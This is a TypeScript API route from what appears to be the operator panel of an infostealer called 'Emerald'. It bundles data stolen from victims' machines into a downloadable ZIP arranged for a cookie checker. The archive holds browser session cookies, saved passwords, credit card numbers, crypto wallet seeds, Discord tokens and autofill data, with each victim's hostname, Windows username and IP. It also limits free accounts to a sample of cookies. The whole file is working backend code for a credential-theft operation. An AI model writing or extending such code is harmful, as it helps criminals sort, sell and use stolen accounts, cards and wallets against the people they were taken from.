import JSZip from "jszip";
import { apiUser, unauthorized } from "@/lib/api";
import { db } from "@/lib/db";
import { isMasked } from "@/lib/visibility";
import { operatorId } from "@/lib/operator";
import { cookieLine } from "@/lib/cookie-format";

export const dynamic = "force-dynamic";

/**
 * Full archive, laid out for a cookie checker.
 *
 * `<PC>_<hash>/Cookies/<Browser>_<Profile>.txt` — one folder per machine, one file per browser.
 * Passwords, cards, wallets, Discord and autofills sit next to it as tab-separated files, plus a
 * root `summary.txt` index.
 *
 * Masked accounts get the Cookies folder only, five rows per client.
 */
const FOLDERS: Record<string, string> = {
  cookies: "Cookies",
  passwords: "Passwords",
  discord: "Discord",
  wallets: "Wallets",
  creditcards: "Cards",
  autofills: "Autofills",
  keywords: "Keywords",
};

const HEADERS: Record<string, string> = {
  passwords: "# url\tusername\tpassword",
  creditcards: "# number\tholder\texpiry\tbrand",
  discord: "# username\ttoken",
  wallets: "# wallet\tsecret",
};

function fileLine(category: string, d: Record<string, unknown>) {
  switch (category) {
    case "passwords":
      return `${d.url ?? ""}\t${d.username ?? ""}\t${d.password ?? ""}`;
    case "discord":
      return `${d.username ?? ""}\t${d.token ?? d.value ?? ""}`;
    case "wallets":
      return `${d.wallet ?? "wallet"}\t${d.seed ?? d.value ?? d.vault ?? ""}`;
    case "creditcards":
      return `${d.number ?? ""}\t${d.holder ?? ""}\t${d.expiry ?? ""}\t${d.brand ?? ""}`;
    case "autofills":
      return `${d.field ?? ""}\t${d.value ?? ""}`;
    case "keywords":
      return `${d.keyword ?? d.value ?? ""}\t${d.file ?? d.path ?? ""}`;
    default:
      return JSON.stringify(d);
  }
}

function safe(value: string) {
  return value.replace(/[^\w.-]+/g, "_").slice(0, 48) || "unknown";
}

export async function GET(req: Request) {
  const user = await apiUser();
  if (!user) return unauthorized();
  const masked = isMasked(user);
  const ownerId = await operatorId();
  const params = new URL(req.url).searchParams;
  const sessionId = params.get("session") || "";
  const hostParam = (params.get("host") || "").trim().toLowerCase();
  const q = (params.get("q") || "").trim().slice(0, 60);
  const stamp = new Date().toISOString().slice(0, 16).replace(/[:T]/g, "-");

  // Grouped table rows address a whole PC by hostname: include every install of that machine.
  const hostSessions = hostParam
    ? (
        await db.session.findMany({ where: { ownerId }, select: { id: true, hostname: true } })
      )
        .filter((s) => s.hostname.trim().toLowerCase() === hostParam)
        .map((s) => s.id)
    : [];
  const rows = await db.logEntry.findMany({
    where: {
      ownerId,
      ...(sessionId ? { sessionId } : hostSessions.length ? { sessionId: { in: hostSessions } } : {}),
      ...(masked ? { category: "cookies" } : {}),
      ...(q
        ? {
            OR: [
              { data: { path: ["domain"], string_contains: q.toLowerCase() } },
              { data: { path: ["url"], string_contains: q.toLowerCase() } },
              { data: { path: ["username"], string_contains: q.toLowerCase() } },
            ],
          }
        : {}),
    },
    include: { session: { select: { id: true, hostname: true, user: true, ip: true, clientId: true, os: true } } },
    orderBy: { createdAt: "desc" },
    take: masked ? 4000 : 200000,
  });

  const machines = new Map<string, string>();
  const cookies = new Map<string, string[]>();
  const files = new Map<string, string[]>();
  const summary: string[] = [
    "# Emerald export",
    `# generated ${new Date().toISOString()}`,
    masked ? "# free account – newest five cookies per client" : "# operator archive",
    "",
    "hostname\tuser\tip\tcookies",
  ];
  const perSession = new Map<string, number>();

  for (const row of rows) {
    const d = row.data as Record<string, unknown>;
    const s = row.session;
    const folder = `${safe(s.hostname)}_${s.id.slice(-8)}`;

    if (row.category === "cookies") {
      if (masked && (perSession.get(s.id) ?? 0) >= 5) continue;
      perSession.set(s.id, (perSession.get(s.id) ?? 0) + 1);

      const browser = safe(String(d.browser ?? "browser"));
      const profile = safe(String(d.profile ?? "default"));
      const path = `${folder}/${FOLDERS.cookies}/${browser}_${profile}.txt`;
      const lines = cookies.get(path) ?? [];
      lines.push(
        cookieLine({
          domain: String(d.domain ?? ""),
          name: String(d.name ?? ""),
          value: String(d.value ?? ""),
          path: String(d.path ?? "/"),
          secure: d.secure !== false,
          httpOnly: Boolean(d.httpOnly),
          expires: (d.expires as number) ?? 0,
        }),
      );
      cookies.set(path, lines);
      continue;
    }

    const path = `${folder}/${FOLDERS[row.category] ?? row.category}.txt`;
    const lines = files.get(path) ?? [];
    if (lines.length === 0 && HEADERS[row.category]) lines.push(HEADERS[row.category]);
    lines.push(fileLine(row.category, d));
    files.set(path, lines);
  }

  // Index + machine cards.
  const seenSession = new Set<string>();
  for (const row of rows) {
    if (seenSession.has(row.sessionId)) continue;
    seenSession.add(row.sessionId);
    const s = row.session;
    const folder = `${safe(s.hostname)}_${s.id.slice(-8)}`;
    summary.push(`${s.hostname}\t${s.user}\t${s.ip}\t${perSession.get(s.id) ?? 0}`);
    machines.set(
      folder,
      [
        `hostname: ${s.hostname}`,
        `windows_user: ${s.user}`,
        `ip: ${s.ip}`,
        `os: ${s.os}`,
        `client_id: ${s.clientId}`,
      ].join("\n"),
    );
  }
  const zip = new JSZip();
  for (const [path, lines] of cookies) {
    zip.file(path, ["# Netscape HTTP Cookie File", ...lines, ""].join("\n"));
  }
  for (const [path, lines] of files) zip.file(path, [...lines, ""].join("\n"));
  for (const [path, body] of machines) zip.file(`${path}/machine.txt`, body);
  if (!masked) zip.file("summary.txt", summary.join("\n") + "\n");

  const buffer = await zip.generateAsync({ type: "nodebuffer", compression: "DEFLATE" });
  return new Response(buffer as unknown as BodyInit, {
    headers: {
      "content-type": "application/zip",
      "content-disposition": `attachment; filename="cookies_export_${stamp}.zip"`,
      "cache-control": "no-store",
    },
  });
}
